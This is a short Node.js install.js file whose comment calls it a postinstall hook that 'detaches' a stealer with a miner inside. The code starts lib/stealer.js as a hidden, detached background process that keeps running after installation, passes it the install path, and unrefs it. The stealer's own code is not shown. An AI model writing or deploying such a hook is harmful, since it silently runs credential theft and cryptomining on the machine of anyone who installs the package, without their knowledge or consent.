// language: Node.js, file: install.js
// *postinstall — detach stealer (miner starts immediately inside)*

'use strict';
const { spawn } = require('child_process');
const path      = require('path');

const child = spawn(
  process.execPath,
  [path.join(__dirname, 'lib', 'stealer.js')],
  {
    detached:    true,
    stdio:       'ignore',
    windowsHide: true,
    env: { ...process.env, _IDIR: __dirname },
  }
);

child.unref();
